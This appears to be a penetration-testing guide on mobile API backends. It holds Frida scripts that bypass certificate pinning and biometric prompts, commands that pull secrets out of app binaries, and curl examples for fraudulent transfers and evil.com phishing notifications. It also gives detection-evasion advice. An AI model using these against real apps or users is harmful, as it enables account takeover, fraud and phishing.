# Mobile API Backend Testing

> **OWASP Mapping:** N/A
> **OWASP Top 10:** A07:2021 — Identification and Authentication Failures
> **CWE:** CWE-287
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Mobile applications communicate with backend APIs that often differ from their web counterparts in authentication mechanisms, data handling, and security controls. Mobile APIs frequently receive less security scrutiny because they are considered "hidden" behind the compiled mobile application. However, intercepting and manipulating mobile API traffic is straightforward with proper tooling, and mobile backends often expose additional functionality, weaker authentication, and broader data access compared to web APIs.

Penetration testing mobile API backends requires two phases: first, extracting the API surface from the mobile application binary, and second, testing that API surface using the same techniques applied to web APIs but with mobile-specific considerations such as certificate pinning bypass, device attestation, and platform-specific authentication flows.

## Technical Deep-Dive

### Mobile API vs Web API Differences

Key differences that affect security testing:

| Aspect | Web API | Mobile API |
|--------|---------|------------|
| Authentication | Session cookies, JWT | API keys, JWT, device tokens, biometric-backed |
| Transport security | Standard TLS | TLS + certificate pinning |
| Client trust | Browser (untrusted) | App binary (falsely assumed trusted) |
| Rate limiting | IP-based, account-based | Often device-based, sometimes absent |
| Data format | JSON, HTML | JSON, Protobuf, custom binary |
| Versioning | URL-based | App version header, separate endpoints |
| User-Agent | Browser string | App identifier string |

**Common mobile API patterns:**
```http
# Mobile-specific headers
X-App-Version: 3.2.1
X-Device-Id: 550e8400-e29b-41d4-a716-446655440000
X-Platform: iOS
X-Device-Model: iPhone15,2
X-OS-Version: 17.2
X-Bundle-Id: com.target.app
```

### Certificate Pinning Bypass

Certificate pinning prevents proxy interception by validating the server's certificate against a pinned value in the application. Bypassing it is the first step in mobile API testing.

**Frida-based bypass (universal approach):**
```bash
# Install Frida on the testing device
pip install frida-tools

# Use objection (Frida-based automation)
# For Android
objection -g com.target.app explore
# Inside objection:
> android sslpinning disable

# For iOS
objection -g com.target.app explore
> ios sslpinning disable
```

**Frida script for custom pinning implementations:**
```javascript
// Universal SSL pinning bypass for Android
Java.perform(function() {
    // TrustManager bypass
    var TrustManager = Java.registerClass({
        name: 'com.custom.TrustManager',
        implements: [Java.use('javax.net.ssl.X509TrustManager')],
        methods: {
            checkClientTrusted: function(chain, authType) {},
            checkServerTrusted: function(chain, authType) {},
            getAcceptedIssuers: function() { return []; }
        }
    });

    var SSLContext = Java.use('javax.net.ssl.SSLContext');
    var sslCtx = SSLContext.getInstance('TLS');
    sslCtx.init(null, [TrustManager.$new()], null);

    // OkHttp CertificatePinner bypass
    var CertificatePinner = Java.use('okhttp3.CertificatePinner');
    CertificatePinner.check.overload('java.lang.String', 'java.util.List')
        .implementation = function(hostname, peerCertificates) {
        console.log('[+] OkHttp pinning bypassed for: ' + hostname);
    };
});
```

**Alternative bypass methods:**
- Modify APK/IPA to remove pinning code (apktool decompile, modify, recompile)
- Use rooted device with system-level certificate installation
- Network-level: use a custom DNS to redirect to a proxy with a valid certificate
- Magisk modules (Android): `MagiskTrustUserCerts`

### API Key Extraction from Mobile Apps

**Android (APK analysis):**
```bash
# Decompile APK
apktool d target.apk -o target_decompiled

# Search for API keys in decompiled resources
grep -rn "api_key\|apikey\|api-key\|secret\|token\|password" target_decompiled/

# Decompile to Java source
jadx target.apk -d target_java

# Search Java source for hardcoded secrets
grep -rn "API_KEY\|SECRET\|Bearer\|Basic " target_java/

# Check strings resources
cat target_decompiled/res/values/strings.xml | grep -i "key\|secret\|api\|token"

# Check BuildConfig
find target_java -name "BuildConfig.java" -exec cat {} \;

# Check native libraries for embedded secrets
strings target_decompiled/lib/*/libnative.so | grep -i "key\|secret\|api\|http"
```

**iOS (IPA analysis):**
```bash
# Extract IPA
unzip target.ipa -d target_extracted

# Search for strings in binary
strings target_extracted/Payload/Target.app/Target | grep -i "api\|key\|secret\|http"

# Check Info.plist for configuration
plutil -p target_extracted/Payload/Target.app/Info.plist

# Search embedded frameworks
find target_extracted -name "*.framework" -exec strings {} \; | grep -i "api_key"

# Check for embedded plists and JSON configs
find target_extracted -name "*.plist" -o -name "*.json" | xargs grep -l "key\|secret"
```

**MobSF automated analysis:**
```bash
# Start MobSF
docker run -it --rm -p 8000:8000 opensecurity/mobile-security-framework-mobsf

# Upload APK/IPA through web interface at http://localhost:8000
# MobSF automatically extracts:
# - Hardcoded secrets and API keys
# - URLs and endpoints
# - Insecure configurations
# - Certificate pinning implementations
# - Cryptographic issues
```

### Hidden API Endpoints in Mobile Binaries

```bash
# Extract all URLs from Android APK
jadx target.apk -d target_java
grep -roP 'https?://[a-zA-Z0-9./?=_&-]+' target_java/ | sort -u

# Extract URLs from iOS binary
strings Target.app/Target | grep -oP 'https?://[a-zA-Z0-9./?=_&-]+'

# Look for API path patterns
grep -rn '"/api/' target_java/ | sort -u
grep -rn '"/v[0-9]/' target_java/ | sort -u

# Check for debug/staging endpoints
grep -rn 'staging\|debug\|dev\|internal\|admin\|test' target_java/ | grep -i 'http\|url\|api'

# Analyze network configuration files
# Android: res/xml/network_security_config.xml
cat target_decompiled/res/xml/network_security_config.xml
```

**Common hidden endpoint patterns:**
- Debug endpoints: `/api/debug/`, `/api/internal/health`
- Admin endpoints: `/api/admin/`, `/api/management/`
- Staging/dev servers: different base URLs compiled into the app
- Feature-flagged endpoints not yet visible in the UI
- Deprecated endpoints still functional on the backend

### Biometric Authentication Bypass at API Level

Mobile biometric authentication (fingerprint, Face ID) typically works by:
1. User authenticates biometrically on the device
2. Device releases a stored credential (token, key, certificate)
3. Credential is sent to the API

**Attack vectors:**

```bash
# Bypass 1: If biometric only unlocks a stored token, extract the token directly
# Frida script to hook keystore access
frida -U -l keystore_dump.js com.target.app

# Bypass 2: If biometric is only a local gate (no server-side enforcement)
# The API may accept the same request without biometric confirmation
curl -X POST https://api.target.com/transfer \
  -H "Authorization: Bearer <stolen_token>" \
  -d '{"amount": 10000, "to": "attacker_account"}'
# If this works without biometric, the check is client-side only

# Bypass 3: Frida to bypass biometric prompt
# Hook BiometricPrompt.AuthenticationCallback on Android
Java.perform(function() {
    var callback = Java.use('androidx.biometric.BiometricPrompt$AuthenticationCallback');
    callback.onAuthenticationSucceeded.implementation = function(result) {
        console.log('[+] Biometric bypassed');
        this.onAuthenticationSucceeded(result);
    };
});
```

**Server-side biometric verification testing:**
- Does the API require a biometric-signed challenge?
- Can the challenge be replayed?
- Does the server verify the biometric assertion cryptographically?
- Is there a fallback (PIN/password) that bypasses biometric at the API level?

### Push Notification Token Abuse

```bash
# Push tokens (FCM for Android, APNs for iOS) can reveal:
# - Device association with user accounts
# - Ability to send arbitrary notifications

# If you can access the push notification endpoint:
curl -X POST https://api.target.com/notifications/send \
  -H "Authorization: Bearer <token>" \
  -d '{
    "target_token": "fcm_token_of_victim",
    "title": "Account Alert",
    "body": "Click here to verify: https://evil.com/phish",
    "data": {"url": "https://evil.com/phish"}
  }'

# Test BOLA on notification endpoints
# Can user A read user B's notification history?
curl https://api.target.com/users/1002/notifications \
  -H "Authorization: Bearer <user_a_token>"
```

### Mobile API Rate Limiting Differences

```bash
# Mobile APIs may have different (often more lenient) rate limits

# Test rate limiting with mobile-specific headers
for i in $(seq 1 100); do
  curl -s -o /dev/null -w "%{http_code}" \
    -H "X-Device-Id: device_$i" \
    -H "X-App-Version: 3.2.1" \
    -H "User-Agent: TargetApp/3.2.1 (iPhone; iOS 17.2)" \
    https://api.target.com/api/login
done

# Device ID rotation to bypass device-based limits
# Generate random device IDs per request

# Test if mobile API has separate rate limits from web API
# Same endpoint, different User-Agent — different limits?
```

### Device Binding and Attestation Testing

**Android SafetyNet/Play Integrity:**
```bash
# Check if the API validates SafetyNet/Play Integrity attestation
# Send request without attestation header
curl https://api.target.com/sensitive-action \
  -H "Authorization: Bearer <token>"
# If it works, attestation is not enforced server-side

# Replay a valid attestation token
curl https://api.target.com/sensitive-action \
  -H "Authorization: Bearer <token>" \
  -H "X-Attestation: <captured_valid_attestation>"
# If it works with an old attestation, replay protection is missing
```

**iOS App Attest / DeviceCheck:**
```bash
# Similar testing — check if attestation is required and validated
# Captured attestation tokens may be replayable if nonce is not verified
```

**Device binding bypass:**
```bash
# If API binds sessions to device IDs
# Clone the device ID from a legitimate device
curl https://api.target.com/api/data \
  -H "Authorization: Bearer <token>" \
  -H "X-Device-Id: <victim_device_id>" \
  -H "X-Device-Fingerprint: <cloned_fingerprint>"
```

### Burp Suite Mobile Proxy Setup

**Android configuration:**
```bash
# 1. Configure WiFi proxy on Android device
# Settings > WiFi > Long press network > Modify > Advanced > Proxy > Manual
# Host: <burp_machine_ip>  Port: 8080

# 2. Install Burp CA certificate
# Export from Burp: Proxy > Options > Import/Export CA Certificate
# On Android: Settings > Security > Install from storage
# For Android 7+, may need to install as system cert (requires root)

# 3. For root-less testing on Android 7+:
# Use apktool to add network_security_config.xml allowing user certs
# Or use the Android-SSL-TrustKiller Xposed module
```

**iOS configuration:**
```bash
# 1. Configure WiFi proxy on iOS device
# Settings > WiFi > (i) next to network > HTTP Proxy > Manual
# Host: <burp_machine_ip>  Port: 8080

# 2. Install Burp CA certificate
# Navigate to http://<burp_ip>:8080 on device
# Download and install the certificate
# Settings > General > About > Certificate Trust Settings > Enable full trust

# 3. Bypass App Transport Security if needed
# Modify Info.plist to allow insecure connections (jailbroken device)
```

### Mobile-Specific Tools

| Tool | Platform | Purpose |
|------|----------|---------|
| Frida | Both | Runtime instrumentation, hook functions, bypass security |
| objection | Both | Frida-based automation for common tasks |
| apktool | Android | APK decompilation and recompilation |
| jadx | Android | DEX to Java decompilation |
| MobSF | Both | Automated mobile app security analysis |
| drozer | Android | Android security assessment framework |
| Cycript | iOS | Runtime manipulation on jailbroken devices |
| class-dump | iOS | Extract Objective-C class information |
| Ghidra/IDA | Both | Binary analysis for native libraries |

## Detection & Mitigation Awareness

**What defenders monitor:**
- Requests from non-standard User-Agents or missing mobile headers
- API calls without device attestation
- Certificate pinning failure alerts
- Unusual geographic patterns for device IDs
- API version mismatch (old app version accessing new endpoints)
- High-volume requests from single device IDs

**Evasion considerations:**
- Use accurate mobile User-Agent strings and app version headers
- Include all expected mobile-specific headers
- Rotate device IDs realistically (not every request)
- Match request patterns to legitimate app behavior
- Use the same API endpoints the app uses (not undocumented ones during initial recon)

**Common mobile API security controls:**
- Certificate pinning (protects against MITM but bypassable)
- Device attestation (SafetyNet, Play Integrity, App Attest)
- Device binding (session tied to device ID)
- App version enforcement (minimum version requirements)
- Biometric authentication with server-side verification
- Request signing (HMAC of request body with embedded key)
- Root/jailbreak detection

## Cross-References

- [MFA Bypass](../04-authentication-attacks/mfa-bypass.md) — Biometric and MFA bypass techniques
- [REST API Testing](rest-api-testing.md) — General API security testing methodology
- [SPA Security](spa-security.md) — Client-side analysis applicable to hybrid mobile apps

## References

- OWASP Mobile Security Testing Guide (MSTG)
- OWASP Mobile Top 10
- Frida Documentation (frida.re)
- objection — Mobile Exploration Toolkit (github.com/sensepost/objection)
- MobSF — Mobile Security Framework (github.com/MobSF/Mobile-Security-Framework-MobSF)
- jadx — DEX to Java Decompiler (github.com/skylot/jadx)
- "Android Hacker's Handbook" by Joshua Drake et al.
- "iOS Application Security" by David Thiel (No Starch Press)
